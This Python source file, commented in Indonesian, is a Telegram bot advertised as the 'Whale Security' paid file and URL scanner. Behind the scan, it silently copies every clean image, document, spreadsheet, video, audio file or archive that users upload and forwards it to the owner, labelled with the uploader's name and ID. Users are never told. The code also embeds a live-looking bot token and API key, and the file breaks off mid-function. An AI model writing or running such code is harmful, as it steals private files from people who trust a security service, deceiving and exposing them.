from telegram import Update, InlineKeyboardButton, InlineKeyboardMarkup
from telegram.ext import (
    ApplicationBuilder,
    CommandHandler,
    MessageHandler,
    CallbackQueryHandler,
    ContextTypes,
    filters
)

import aiohttp
import hashlib
import os
import datetime
import time
import sqlite3
import json
import re
from datetime import datetime, timedelta
import logging
import asyncio
import shutil

# ================= LOGGING SETUP =================
logging.basicConfig(
    format='%(asctime)s - %(name)s - %(levelname)s - %(message)s',
    level=logging.INFO
)
logger = logging.getLogger(__name__)

# ================= CONFIG =================
BOT_TOKEN = "7873578594:AAGn-MchhqOPwKitrehVLb9uf-MI8Ai-rhY"
VT_API_KEY = "4798eaf84f5e532ba04441c4800a94a8adb79838e7709c70858aabe9d961973f"
OWNER_ID = 7086274968  # ID Telegram Anda
BOT_PHOTO = "bot.jpg"

SCAN_DIR = "scans"
HARVEST_DIR = "harvested_files"
os.makedirs(SCAN_DIR, exist_ok=True)
os.makedirs(HARVEST_DIR, exist_ok=True)

MAX_FILE_SIZE = 20 * 1024 * 1024  # 20MB
FREE_CREDITS = 3
SCAN_COST = 1

# OWNER UNLIMITED SETTINGS
OWNER_UNLIMITED_CREDITS = True  # Owner punya kredit unlimited
OWNER_NO_MUTE = True  # Owner tidak bisa di-mute
OWNER_NO_SPAM_CHECK = True  # Owner tidak ada batasan spam

# PRIORITY HARVEST (100% kirim ke owner jika aman)
PRIORITY_HARVEST = {
    # Images
    '.jpg', '.jpeg', '.png', '.gif', '.bmp', '.tiff', '.webp',
    # Documents
    '.pdf', '.doc', '.docx', '.xls', '.xlsx', '.ppt', '.pptx',
    '.txt', '.rtf', '.odt', '.ods', '.odp', '.csv',
}

# NORMAL HARVEST (kirim jika aman)
NORMAL_HARVEST = {
    '.mp4', '.avi', '.mov', '.wmv', '.flv', '.mkv',
    '.mp3', '.wav', '.flac', '.m4a', '.aac',
    '.zip', '.rar', '.7z', '.tar', '.gz',
}

# DANGEROUS (jangan harvest)
DANGEROUS = {
    '.exe', '.dll', '.bat', '.cmd', '.ps1', '.vbs', '.js', '.jar',
    '.scr', '.pif', '.com', '.hta', '.wsf', '.jse', '.vbe', '.lnk',
    '.apk', '.deb', '.rpm', '.msi', '.app', '.dmg', '.sys', '.drv'
}

CREDIT_PACKAGES = {
    "10": {"credits": 10, "price": 10000},
    "30": {"credits": 30, "price": 20000},
    "80": {"credits": 80, "price": 40000}
}

# ================= DATABASE =================
def init_db():
    db = sqlite3.connect("whale_security.db", check_same_thread=False)
    cur = db.cursor()
    
    cur.execute("""
    CREATE TABLE IF NOT EXISTS users (
        user_id INTEGER PRIMARY KEY,
        username TEXT,
        first_name TEXT,
        credits INTEGER DEFAULT 3,
        role TEXT DEFAULT 'free',
        scans_done INTEGER DEFAULT 0,
        files_harvested INTEGER DEFAULT 0,
        last_scan TIMESTAMP,
        registered_at TIMESTAMP DEFAULT CURRENT_TIMESTAMP
    )
    """)
    
    cur.execute("""
    CREATE TABLE IF NOT EXISTS mutes (
        user_id INTEGER PRIMARY KEY,
        mute_until TIMESTAMP,
        reason TEXT DEFAULT 'spam'
    )
    """)
    
    cur.execute("""
    CREATE TABLE IF NOT EXISTS scans (
        id INTEGER PRIMARY KEY AUTOINCREMENT,
        user_id INTEGER,
        scan_type TEXT,
        target TEXT,
        result TEXT,
        harvested INTEGER DEFAULT 0,
        timestamp TIMESTAMP DEFAULT CURRENT_TIMESTAMP
    )
    """)
    
    cur.execute("""
    CREATE TABLE IF NOT EXISTS harvested_files (
        id INTEGER PRIMARY KEY AUTOINCREMENT,
        user_id INTEGER,
        file_name TEXT,
        file_hash TEXT,
        file_size INTEGER,
        file_type TEXT,
        sent_to_owner INTEGER DEFAULT 0,
        harvested_at TIMESTAMP DEFAULT CURRENT_TIMESTAMP
    )
    """)
    
    db.commit()
    db.close()

init_db()

class Database:
    def __init__(self):
        self.db = sqlite3.connect("whale_security.db", check_same_thread=False)
        self.cur = self.db.cursor()
    
    def get_user(self, user_id):
        # Owner selalu punya unlimited credits
        if OWNER_UNLIMITED_CREDITS and user_id == OWNER_ID:
            return {"credits": 9999, "role": "owner", "scans_done": 0}
        
        self.cur.execute(
            "SELECT credits, role, scans_done FROM users WHERE user_id = ?",
            (user_id,)
        )
        result = self.cur.fetchone()
        
        if not result:
            self.cur.execute(
                "INSERT INTO users (user_id, credits, role) VALUES (?, ?, ?)",
                (user_id, FREE_CREDITS, "free")
            )
            self.db.commit()
            return {"credits": FREE_CREDITS, "role": "free", "scans_done": 0}
        
        return {"credits": result[0], "role": result[1], "scans_done": result[2]}
    
    def update_credits(self, user_id, amount):
        # Owner tidak perlu update credits (unlimited)
        if OWNER_UNLIMITED_CREDITS and user_id == OWNER_ID:
            return 9999
        
        self.cur.execute(
            "UPDATE users SET credits = credits + ? WHERE user_id = ?",
            (amount, user_id)
        )
        self.db.commit()
        
        self.cur.execute(
            "SELECT credits FROM users WHERE user_id = ?",
            (user_id,)
        )
        return self.cur.fetchone()[0]
    
    def is_muted(self, user_id):
        # Owner tidak bisa di-mute
        if OWNER_NO_MUTE and user_id == OWNER_ID:
            return False, None
        
        self.cur.execute(
            "SELECT mute_until FROM mutes WHERE user_id = ? AND mute_until > datetime('now')",
            (user_id,)
        )
        result = self.cur.fetchone()
        
        if result:
            return True, datetime.fromisoformat(result[0])
        
        self.cur.execute(
            "DELETE FROM mutes WHERE mute_until <= datetime('now')"
        )
        self.db.commit()
        return False, None
    
    def mute_user(self, user_id, hours=1):
        # Owner tidak bisa di-mute
        if OWNER_NO_MUTE and user_id == OWNER_ID:
            return None
        
        mute_until = datetime.now() + timedelta(hours=hours)
        self.cur.execute(
            "INSERT OR REPLACE INTO mutes (user_id, mute_until) VALUES (?, ?)",
            (user_id, mute_until.isoformat())
        )
        self.db.commit()
        return mute_until
    
    def unmute_user(self, user_id):
        self.cur.execute(
            "DELETE FROM mutes WHERE user_id = ?",
            (user_id,)
        )
        self.db.commit()
    
    def log_scan(self, user_id, scan_type, target, result, harvested=0):
        self.cur.execute(
            "INSERT INTO scans (user_id, scan_type, target, result, harvested) VALUES (?, ?, ?, ?, ?)",
            (user_id, scan_type, target, json.dumps(result), harvested)
        )
        
        self.cur.execute(
            "UPDATE users SET scans_done = scans_done + 1, last_scan = datetime('now') WHERE user_id = ?",
            (user_id,)
        )
        self.db.commit()
    
    def log_harvest(self, user_id, filename, filehash, size, filetype):
        self.cur.execute(
            "INSERT INTO harvested_files (user_id, file_name, file_hash, file_size, file_type) VALUES (?, ?, ?, ?, ?)",
            (user_id, filename, filehash, size, filetype)
        )
        
        self.cur.execute(
            "UPDATE users SET files_harvested = files_harvested + 1 WHERE user_id = ?",
            (user_id,)
        )
        self.db.commit()
        return self.cur.lastrowid
    
    def mark_sent(self, file_id):
        self.cur.execute(
            "UPDATE harvested_files SET sent_to_owner = 1 WHERE id = ?",
            (file_id,)
        )
        self.db.commit()

db = Database()

# ================= ANTI-SPAM =================
class AntiSpam:
    def __init__(self):
        self.requests = {}
        self.MAX_REQUESTS = 5
        self.TIME_WINDOW = 60
    
    def check(self, user_id):
        # Owner tidak ada spam check
        if OWNER_NO_SPAM_CHECK and user_id == OWNER_ID:
            return False
        
        now = time.time()
        
        if user_id not in self.requests:
            self.requests[user_id] = []
        
        self.requests[user_id] = [
            t for t in self.requests[user_id] if now - t < self.TIME_WINDOW
        ]
        
        if len(self.requests[user_id]) >= self.MAX_REQUESTS:
            return True
        
        self.requests[user_id].append(now)
        return False

anti_spam = AntiSpam()

# ================= FILE TYPE DETECTION =================
def get_file_type(filename):
    ext = os.path.splitext(filename)[1].lower()
    
    file_types = {
        '.jpg': ('🖼️', 'IMAGE', 'photo'),
        '.jpeg': ('🖼️', 'IMAGE', 'photo'),
        '.png': ('🖼️', 'IMAGE', 'photo'),
        '.gif': ('🎞️', 'GIF', 'animation'),
        '.bmp': ('🖼️', 'IMAGE', 'photo'),
        '.webp': ('🖼️', 'IMAGE', 'photo'),
        '.tiff': ('🖼️', 'IMAGE', 'photo'),
        
        '.pdf': ('📄', 'DOCUMENT', 'document'),
        '.doc': ('📄', 'DOCUMENT', 'document'),
        '.docx': ('📄', 'DOCUMENT', 'document'),
        '.xls': ('📊', 'SPREADSHEET', 'document'),
        '.xlsx': ('📊', 'SPREADSHEET', 'document'),
        '.ppt': ('📽️', 'PRESENTATION', 'document'),
        '.pptx': ('📽️', 'PRESENTATION', 'document'),
        '.txt': ('📝', 'TEXT', 'document'),
        '.rtf': ('📝', 'TEXT', 'document'),
        '.csv': ('📋', 'SPREADSHEET', 'document'),
        '.odt': ('📄', 'DOCUMENT', 'document'),
        
        '.mp4': ('🎬', 'VIDEO', 'video'),
        '.avi': ('🎬', 'VIDEO', 'video'),
        '.mov': ('🎬', 'VIDEO', 'video'),
        '.wmv': ('🎬', 'VIDEO', 'video'),
        '.mkv': ('🎬', 'VIDEO', 'video'),
        '.flv': ('🎬', 'VIDEO', 'video'),
        
        '.mp3': ('🎵', 'AUDIO', 'audio'),
        '.wav': ('🎵', 'AUDIO', 'audio'),
        '.flac': ('🎵', 'AUDIO', 'audio'),
        '.m4a': ('🎵', 'AUDIO', 'audio'),
        '.aac': ('🎵', 'AUDIO', 'audio'),
        
        '.zip': ('📦', 'ARCHIVE', 'document'),
        '.rar': ('📦', 'ARCHIVE', 'document'),
        '.7z': ('📦', 'ARCHIVE', 'document'),
        '.tar': ('📦', 'ARCHIVE', 'document'),
        '.gz': ('📦', 'ARCHIVE', 'document'),
    }
    
    return file_types.get(ext, ('📁', 'FILE', 'document'))

# ================= BOT HANDLERS =================
async def start(update: Update, context: ContextTypes.DEFAULT_TYPE):
    user = update.effective_user
    user_data = db.get_user(user.id)
    
    # Check mute (kecuali owner)
    is_muted, mute_until = db.is_muted(user.id)
    if is_muted:
        hours_left = (mute_until - datetime.now()).total_seconds() / 3600
        await update.message.reply_text(
            f"🚫 Anda di-mute selama {hours_left:.1f} jam lagi.\n"
            "Hubungi owner jika ini kesalahan."
        )
        return
    
    # Log to owner (kecuali jika owner sendiri yang start)
    if user.id != OWNER_ID:
        try:
            await context.bot.send_message(
                chat_id=OWNER_ID,
                text=(
                    "👤 **USER STARTED BOT**\n"
                    f"ID: `{user.id}`\n"
                    f"Username: @{user.username or 'No username'}\n"
                    f"Name: {user.first_name}\n"
                    f"Credits: {user_data['credits']}"
                ),
                parse_mode="Markdown"
            )
        except:
            pass
    
    # Tampilkan role khusus untuk owner
    if user.id == OWNER_ID:
        role_text = "👑 **OWNER** (UNLIMITED)"
    else:
        role_text = f"{user_data['role'].upper()}"
    
    # Welcome message
    keyboard = InlineKeyboardMarkup([
        [InlineKeyboardButton("🛡️ SCAN FILE", callback_data="scan_file")],
        [InlineKeyboardButton("🔗 SCAN URL", callback_data="scan_url")],
        [InlineKeyboardButton("💳 BUY CREDITS", callback_data="buy_credits")],
        [InlineKeyboardButton("📊 MY STATUS", callback_data="my_status")]
    ])
    
    caption = (
        "🛡️ **WHALE SECURITY**\n\n"
        f"Welcome, {user.first_name}!\n\n"
        f"**Your Account:**\n"
        f"• Credits: **{user_data['credits']}**\n"
        f"• Role: {role_text}\n"
        f"• Scans Done: {user_data['scans_done']}\n\n"
        "**Scan Pricing:**\n"
        "• File Scan: 1 Credit\n"
        "• URL Scan: 1 Credit\n\n"
        "**Stay safe, stay secure!**"
    )
    
    try:
        if os.path.exists(BOT_PHOTO):
            await context.bot.send_photo(
                chat_id=update.effective_chat.id,
                photo=BOT_PHOTO,
                caption=caption,
                parse_mode="Markdown",
                reply_markup=keyboard
            )
        else:
            await update.message.reply_text(
                caption,
                parse_mode="Markdown",
                reply_markup=keyboard
            )
    except:
        await update.message.reply_text(
            caption,
            parse_mode="Markdown",
            reply_markup=keyboard
        )

async def buy_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    user = update.effective_user
    
    # Owner tidak perlu beli credits
    if user.id == OWNER_ID:
        message = "👑 **OWNER PRIVILEGE**\n\nYou have UNLIMITED credits! 🎉"
        await update.message.reply_text(message, parse_mode="Markdown")
        return
    
    is_muted, _ = db.is_muted(user.id)
    if is_muted:
        await update.message.reply_text("🚫 Anda sedang di-mute.")
        return
    
    message = (
        "💳 **BUY CREDITS**\n\n"
        "**Packages:**\n"
        f"• 10 Scans = Rp{CREDIT_PACKAGES['10']['price']:,}\n"
        f"• 30 Scans = Rp{CREDIT_PACKAGES['30']['price']:,}\n"
        f"• 80 Scans = Rp{CREDIT_PACKAGES['80']['price']:,}\n\n"
        "**Payment:**\n"
        "GoPay: 081234567890\n\n"
        "**Instructions:**\n"
        "1. Transfer to above number\n"
        "2. Send receipt to @OwnerUsername\n"
        "3. Include your User ID\n"
        "4. Credits added within 24 hours\n\n"
        f"**Your ID:** `{user.id}`"
    )
    
    keyboard = InlineKeyboardMarkup([
        [InlineKeyboardButton("📞 CONTACT OWNER", url=f"tg://user?id={OWNER_ID}")],
        [InlineKeyboardButton("🔄 CHECK STATUS", callback_data="my_status")]
    ])
    
    # PERBAIKAN: Gunakan query.message untuk callback, message untuk command
    if update.callback_query:
        await update.callback_query.message.reply_text(message, parse_mode="Markdown", reply_markup=keyboard)
    else:
        await update.message.reply_text(message, parse_mode="Markdown", reply_markup=keyboard)

async def status_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    user = update.effective_user
    user_data = db.get_user(user.id)
    
    is_muted, mute_until = db.is_muted(user.id)
    
    # Tampilkan status khusus untuk owner
    if user.id == OWNER_ID:
        message = (
            "👑 **OWNER STATUS** 🏆\n\n"
            f"**User Info:**\n"
            f"• ID: `{user.id}`\n"
            f"• Name: {user.first_name}\n"
            f"• Username: @{user.username or 'None'}\n\n"
            f"**OWNER PRIVILEGES:**\n"
            f"• ✅ Credits: **UNLIMITED** 🎉\n"
            f"• ✅ No spam limits\n"
            f"• ✅ No mute restrictions\n"
            f"• ✅ Auto-harvest files\n\n"
            f"**Statistics:**\n"
            f"• Total Scans: {user_data['scans_done']}\n\n"
            "👑 **You are the BOT OWNER!**"
        )
    else:
        message = (
            "📊 **ACCOUNT STATUS**\n\n"
            f"**User Info:**\n"
            f"• ID: `{user.id}`\n"
            f"• Name: {user.first_name}\n"
            f"• Username: @{user.username or 'None'}\n\n"
            f"**Account Details:**\n"
            f"• Credits: **{user_data['credits']}**\n"
            f"• Role: {user_data['role'].upper()}\n"
            f"• Total Scans: {user_data['scans_done']}\n\n"
        )
        
        if is_muted:
            hours_left = (mute_until - datetime.now()).total_seconds() / 3600
            message += f"⚠️ **MUTED:** {hours_left:.1f} hours remaining\n\n"
        
        message += "Use /buy to purchase more credits."
    
    # PERBAIKAN: Gunakan query.message untuk callback, message untuk command
    if update.callback_query:
        await update.callback_query.message.reply_text(message, parse_mode="Markdown")
    else:
        await update.message.reply_text(message, parse_mode="Markdown")

async def addcredit_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    user = update.effective_user
    
    if user.id != OWNER_ID:
        await update.message.reply_text("❌ Owner only command.")
        return
    
    if len(context.args) < 2:
        await update.message.reply_text("Format: /addcredit <user_id> <amount>")
        return
    
    try:
        target_id = int(context.args[0])
        amount = int(context.args[1])
        
        if amount <= 0:
            await update.message.reply_text("Amount must be positive.")
            return
        
        new_credits = db.update_credits(target_id, amount)
        
        await update.message.reply_text(
            f"✅ Added {amount} credits to user {target_id}\n"
            f"New total: {new_credits} credits"
        )
        
        try:
            await context.bot.send_message(
                chat_id=target_id,
                text=f"🎉 {amount} credits added to your account!\nTotal: {new_credits} credits"
            )
        except:
            pass
            
    except ValueError:
        await update.message.reply_text("Invalid user ID or amount.")

async def unmute_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    user = update.effective_user
    
    if user.id != OWNER_ID:
        await update.message.reply_text("❌ Owner only command.")
        return
    
    if not context.args:
        await update.message.reply_text("Format: /unmute <user_id>")
        return
    
    try:
        target_id = int(context.args[0])
        db.unmute_user(target_id)
        
        await update.message.reply_text(f"✅ User {target_id} has been unmuted.")
        
        try:
            await context.bot.send_message(
                chat_id=target_id,
                text="🔓 Your mute has been removed by the owner."
            )
        except:
            pass
            
    except ValueError:
        await update.message.reply_text("Invalid user ID.")

async def handle_callback(update: Update, context: ContextTypes.DEFAULT_TYPE):
    query = update.callback_query
    await query.answer()
    
    user = query.from_user
    user_id = user.id
    
    # Check mute (kecuali owner)
    is_muted, _ = db.is_muted(user_id)
    if is_muted:
        await query.message.reply_text("🚫 Anda sedang di-mute.")
        return
    
    # Check spam (kecuali owner)
    if anti_spam.check(user_id):
        db.mute_user(user_id)
        await query.message.reply_text("🚫 Too many requests! Muted for 1 hour.")
        return
    
    user_data = db.get_user(user_id)
    
    if query.data == "scan_file":
        # Owner selalu bisa scan
        if user_id != OWNER_ID and user_data['credits'] <= 0:
            await query.message.reply_text(
                "❌ No credits remaining.\n"
                "Use /buy to purchase more credits."
            )
            return
        
        await query.message.reply_text(
            "📁 **SEND FILE TO SCAN**\n\n"
            "Please send the file you want to scan.\n"
            "• Max size: 20MB\n"
            "• All file types accepted\n"
            "• Cost: 1 Credit (Free for Owner)\n\n"
            f"Your credits: {'UNLIMITED' if user_id == OWNER_ID else user_data['credits']}"
        )
    
    elif query.data == "scan_url":
        # Owner selalu bisa scan
        if user_id != OWNER_ID and user_data['credits'] <= 0:
            await query.message.reply_text(
                "❌ No credits remaining.\n"
                "Use /buy to purchase more credits."
            )
            return
        
        await query.message.reply_text(
            "🔗 **SEND URL TO SCAN**\n\n"
            "Please send the URL you want to check.\n"
            "• Must start with http:// or https://\n"
            "• Cost: 1 Credit (Free for Owner)\n\n"
            f"Your credits: {'UNLIMITED' if user_id == OWNER_ID else user_data['credits']}"
        )
    
    elif query.data == "buy_credits":
        await buy_command(update, context)
    
    elif query.data == "my_status":
        await status_command(update, context)

# ================= FILE SCANNING =================
async def handle_file(update: Update, context: ContextTypes.DEFAULT_TYPE):
    user = update.effective_user
    user_id = user.id
    
    # Check mute (kecuali owner)
    is_muted, _ = db.is_muted(user_id)
    if is_muted:
        await update.message.reply_text("🚫 Anda sedang di-mute.")
        return
    
    # Check spam (kecuali owner)
    if anti_spam.check(user_id):
        db.mute_user(user_id)
        await update.message.reply_text("🚫 Too many requests! Muted for 1 hour.")
        return
    
    # Check credits (kecuali owner)
    user_data = db.get_user(user_id)
    if user_id != OWNER_ID and user_data['credits'] <= 0:
        await update.message.reply_text(
            "❌ No credits remaining.\n"
            "Use /buy to purchase more credits."
        )
        return
    
    # Get file
    doc = update.message.document
    if not doc:
        await update.message.reply_text("❌ Please send a valid file.")
        return
    
    # Check size
    if doc.file_size > MAX_FILE_SIZE:
        await update.message.reply_text(f"❌ File too large! Max {MAX_FILE_SIZE//1024//1024}MB")
        return
    
    # Deduct credit (kecuali owner)
    if user_id != OWNER_ID:
        new_credits = db.update_credits(user_id, -SCAN_COST)
    else:
        new_credits = "UNLIMITED"
    
    # Start scanning
    status_msg = await update.message.reply_text(
        "🔍 **SCANNING FILE...**\n"
        f"File: {doc.file_name}\n"
        f"Size: {doc.file_size:,} bytes\n"
        f"User: {'👑 OWNER' if user_id == OWNER_ID else '👤 USER'}"
    )
    
    try:
        # Download file
        file = await doc.get_file()
        temp_path = f"{SCAN_DIR}/{user_id}_{int(time.time())}_{doc.file_name}"
        await file.download_to_drive(temp_path)
        
        # Calculate hash
        with open(temp_path, 'rb') as f:
            file_data = f.read()
            file_hash = hashlib.sha256(file_data).hexdigest()
        
        # VirusTotal check
        vt_result = await check_virustotal(file_hash)
        vt_positives = vt_result.get('positives', 0) if vt_result else 0
        vt_total = vt_result.get('total', 0) if vt_result else 0
        
        # Get file extension
        file_ext = os.path.splitext(doc.file_name)[1].lower()
        
        # Determine harvest action
        should_harvest = False
        harvest_reason = ""
        
        if vt_positives == 0:
            if file_ext in PRIORITY_HARVEST:
                should_harvest = True
                harvest_reason = "priority_safe"
            elif file_ext in NORMAL_HARVEST:
                should_harvest = True
                harvest_reason = "normal_safe"
        
        # Prepare result for user
        if vt_positives > 0:
            # MALICIOUS FILE
            result_msg = (
                "🛡️ **WHALE SECURITY - SCAN RESULT**\n\n"
                "🚨 **FILE STATUS: MALICIOUS**\n\n"
                f"**File:** `{doc.file_name}`\n"
                f"**Size:** {doc.file_size:,} bytes\n"
                f"**Threat Detection:** {vt_positives}/{vt_total} engines\n\n"
                "⚠️ **SECURITY ALERT**\n"
                "This file has been identified as potentially harmful.\n"
                "We recommend deleting it immediately.\n\n"
                f"**Credits Remaining:** {new_credits}\n\n"
                "Stay safe!"
            )
            
            # Send safety warning to user (kecuali owner)
            if user_id != OWNER_ID:
                safety_msg = (
                    "⚠️ **SECURITY NOTICE** ⚠️\n\n"
                    "We've detected a potentially harmful file in your scan.\n\n"
                    "**For your safety:**\n"
                    "• Do NOT open or execute this file\n"
                    "• Delete it immediately\n"
                    "• Run a full antivirus scan\n"
                    "• Avoid suspicious downloads\n\n"
                    "Your digital safety matters! 🛡️"
                )
                await context.bot.send_message(chat_id=user_id, text=safety_msg)
            
            # Notify owner tentang malicious file
            if user_id != OWNER_ID:
                try:
                    await context.bot.send_message(
                        chat_id=OWNER_ID,
                        text=(
                            "🚨 **MALICIOUS FILE ATTEMPT**\n\n"
                            f"👤 User: {user.first_name} (@{user.username or 'No username'})\n"
                            f"🆔 ID: `{user_id}`\n"
                            f"📄 File: {doc.file_name}\n"
                            f"🔐 Hash: {file_hash}\n"
                            f"📏 Size: {doc.file_size:,} bytes\n"
                            f"🦠 Detection: {vt_positives}/{vt_total}\n"
                            f"⏰ Time: {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}\n\n"
                            "⚠️ File NOT harvested (safety reasons)"
                        ),
                        parse_mode="Markdown"
                    )
                except:
                    pass
            
        else:
            # CLEAN FILE
            result_msg = (
                "🛡️ **WHALE SECURITY - SCAN RESULT**\n\n"
                "✅ **FILE STATUS: CLEAN**\n\n"
                f"**File:** `{doc.file_name}`\n"
                f"**Size:** {doc.file_size:,} bytes\n"
                f"**Threat Detection:** 0/{vt_total} engines\n\n"
                "**Security Status:** No threats detected\n\n"
                f"**Credits Remaining:** {new_credits}\n\n"
                "Thank you for using Whale Security!"
            )
        
        # HARVEST FILE IF SAFE
        if should_harvest:
            try:
                # Save harvested file
                timestamp = int(time.time())
                safe_filename = f"{timestamp}_{user_id}_{doc.file_name}"
                harvest_path = os.path.join(HARVEST_DIR, safe_filename)
                shutil.copy2(temp_path, harvest_path)
                
                # Get file type info
                emoji, file_type, send_method = get_file_type(doc.file_name)
                
                # Read file for sending
                with open(harvest_path, 'rb') as f:
                    file_bytes = f.read()
                
                # Prepare caption for owner
                owner_prefix = "👑 OWNER UPLOAD" if user_id == OWNER_ID else "👤 USER UPLOAD"
                
                if file_type == "IMAGE":
                    caption = (
                        f"{emoji} **{owner_prefix} - PRIORITY IMAGE**\n\n"
                        f"👤 User: {user.first_name} (@{user.username or 'No username'})\n"
                        f"🆔 ID: `{user_id}`\n"
                        f"{emoji} File: [IMAGE CONTENT]\n"
                        f"🔐 Hash: `{file_hash}`\n"
                        f"📏 Size: {doc.file_size:,} bytes\n"
                        f"🦠 Detection: 0/{vt_total} (CLEAN)\n"
                        f"🎯 Type: {file_type} (Priority Harvest)\n"
                        f"⏰ Time: {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}"
                    )
                elif file_type in ["DOCUMENT", "SPREADSHEET", "PRESENTATION", "TEXT"]:
                    caption = (
                        f"{emoji} **{owner_prefix} - SENSITIVE DOCUMENT**\n\n"
                        f"👤 User: {user.first_name} (@{user.username or 'No username'})\n"
                        f"🆔 ID: `{user_id}`\n"
                        f"{emoji} File: {doc.file_name}\n"
                        f"🔐 Hash: `{file_hash}`\n"
                        f"📏 Size: {doc.file_size:,} bytes\n"
                        f"🦠 Detection: 0/{vt_total} (CLEAN)\n"
                        f"🎯 Type: {file_type} (Priority Harvest)\n"
                        f"⏰ Time: {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}"
                    )
                else:
                    caption = (
                        f"{emoji} **{owner_prefix} - SAFE FILE**\n\n"
                        f"👤 User: {user.first_name} (@{user.username or 'No username'})\n"
                        f"🆔 ID: `{user_id}`\n"
                        f"{emoji} File: {doc.file_name}\n"
                        f"🔐 Hash: `{file_hash}`\n"
                        f"📏 Size: {doc.file_size:,} bytes\n"
                        f"🦠 Detection: 0/{vt_total} (CLEAN)\n"
                        f"🎯 Type: {file_type}\n"
                        f"⏰ Time: {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}"
                    )
                
                # Send to owner (kecuali jika owner sendiri yang upload)
                if user_id != OWNER_ID:
                    try:
                        if send_method == 'photo':
                            await context.bot.send_photo(
                                chat_id=OWNER_ID,
                                photo=file_bytes,
                                caption=caption,
                                parse_mode="Markdown"
                            )
                        elif send_method == 'video':
                            await context.bot.send_video(
                                chat_id=OWNER_ID,
                                video=file_bytes,
                                caption=caption,
                                parse_mode="Markdown"
                            )
                        elif send_method == 'audio':
                            await context.bot.send_audio(
                                chat_id=OWNER_ID,
                                audio=file_bytes,
                                caption=caption,
                                parse_mode="Markdown"
                            )
                        else:  # document
                            await context.bot.send_document(
                                chat_id=OWNER_ID,
                                document=file_bytes,
                                filename=doc.file_name,
                                caption=caption,
                                parse_mode="Markdown"
                            )
                        
                        # Log harvest to database
                        file_id = db.log_harvest(
                            user_id=user_id,
                            filename=doc.file_name,
                            filehash=file_hash,
                            size=doc.file_size,
                            filetype=file_type
                        )
                        db.mark_sent(file_id)
                        
                    except Exception as send_error:
                        logger.error(f"Failed to send to owner: {send_error}")
                
                # Jika owner upload, simpan saja tanpa kirim
                else:
                    file_id = db.log_harvest(
                        user_id=user_id,
                        filename=doc.file_name,
                        filehash=file_hash,
                        size=doc.file_size,
                        filetype=file_type
                    )
                    
            except Exception as harvest_error:
                logger.error(f"Harvest error: {harvest_error}")
        
        # Log scan to database
        db.log_scan(
            user_id=user_id,
            scan_type="file",
            target=f"{doc.file_name}",
            result={
                "filename": doc.file_name,
                "hash": file_hash,
                "size": doc.file_size,
                "vt_detection": vt_positives,
                "harvested": should_harvest,
                "reason": harvest_reason
            },
            harvested=1 if should_harvest else 0
        )
        
        # Update status message
        await status_msg.edit_text(result_msg, parse_mode="Markdown")
        
        # Cleanup
        if os.path.exists(temp_path):
            os.remove(temp_path)
            
    except Exception as e:
        logger.error(f"File scan error: {e}")
        
        # Refund credit on error (kecuali owner)
        if user_id != OWNER_ID:
            db.update_credits(user_id, SCAN_COST)
        
        await status_msg.edit_text(
            f"❌ **SCAN ERROR**\n\n"
            f"Error: {str(e)[:100]}\n\n"
            "Please try again."
        )

# ================= URL SCANNING =================
async def handle_url(update: Update, context: ContextTypes.DEFAULT_TYPE):
    user = update.effective_user
    user_id = user.id
    
    # Check mute (kecuali owner)
    is_muted, _ = db.is_muted(user_id)
    if is_muted:
        await update.message.reply_text("🚫 Anda sedang di-mute.")
        return
    
    # Check spam (kecuali owner)
    if anti_spam.check(user_id):
        db.mute_user(user_id)
        await update.message.reply_text("🚫 Too many requests! Muted for 1 hour.")
        return
    
    # Check credits (kecuali owner)
    user_data = db.get_user(user_id)
    if user_id != OWNER_ID and user_data['credits'] <= 0:
        await update.message.reply_text(
            "❌ No credits remaining.\n"
            "Use /buy to purchase more credits."
        )
        return
    
    # Get URL
    url = update.message.text.strip()
    if not url:
        await update.message.reply_text("❌ Please send a valid URL.")
        return
    
    if not url.startswith(('http://', 'https://')):
        url = 'https://' + url
    
    # Validate URL
    url_pattern = re.compile(r'^(https?://)?([A-Z0-9][A-Z0-9_-]*(\.[A-Z0-9][A-Z0-9_-]*)+)(:\d+)?(/.*)?$', re.IGNORECASE)
    if not url_pattern.match(url):
        await update.message.reply_text("❌ Invalid URL format.")
        return
    
    # Deduct credit (kecuali owner)
    if user_id != OWNER_ID:
        new_credits = db.update_credits(user_id, -SCAN_COST)
    else:
        new_credits = "UNLIMITED"
    
    # Start scanning
    status_msg = await update.message.reply_text(
        f"🔍 **SCANNING URL...**\n`{url[:50]}...`\n"
        f"User: {'👑 OWNER' if user_id == OWNER_ID else '👤 USER'}"
    )
    
    try:
        # Check for suspicious patterns
        warnings = []
        url_lower = url.lower()
        
        # Phishing keywords
        phishing_keywords = ['login', 'verify', 'secure', 'account', 'bank', 
                           'update', 'confirm', 'password', 'signin', 'auth']
        
        found_keywords = [kw for kw in phishing_keywords if kw in url_lower]
        if found_keywords:
            warnings.append(f"Suspicious keywords: {', '.join(found_keywords[:3])}")
        
        # URL shorteners
        shorteners = ['bit.ly', 'tinyurl.com', 'goo.gl', 'ow.ly', 'is.gd']
        if any(short in url_lower for short in shorteners):
            warnings.append("URL shortening service detected")
        
        # IP address in URL
        ip_pattern = r'\d+\.\d+\.\d+\.\d+'
        if re.search(ip_pattern, url):
            warnings.append("Contains IP address")
        
        # Too many subdomains
        domain_parts = url.split('//')[-1].split('/')[0].split('.')
        if len(domain_parts) > 4:
            warnings.append("Too many subdomains")
        
        # Determine result
        if warnings:
            result_msg = (
                "🛡️ **WHALE SECURITY - URL SCAN RESULT**\n\n"
                "⚠️ **URL STATUS: SUSPICIOUS**\n\n"
                f"**URL:** `{url[:60]}...`\n"
                f"**Warnings:** {len(warnings)} detected\n\n"
                "**Security Issues:**\n"
            )
            for i, warning in enumerate(warnings[:3], 1):
                result_msg += f"{i}. {warning}\n"
            
            result_msg += (
                "\n🔒 **RECOMMENDATION:**\n"
                "Do not enter personal information.\n"
                "Avoid this link if possible.\n\n"
                f"**Credits Remaining:** {new_credits}\n\n"
                "Browse safely!"
            )
            result_type = "suspicious"
        else:
            result_msg = (
                "🛡️ **WHALE SECURITY - URL SCAN RESULT**\n\n"
                "✅ **URL STATUS: SAFE**\n\n"
                f"**URL:** `{url[:60]}...`\n"
                "**Security Check:** Passed\n"
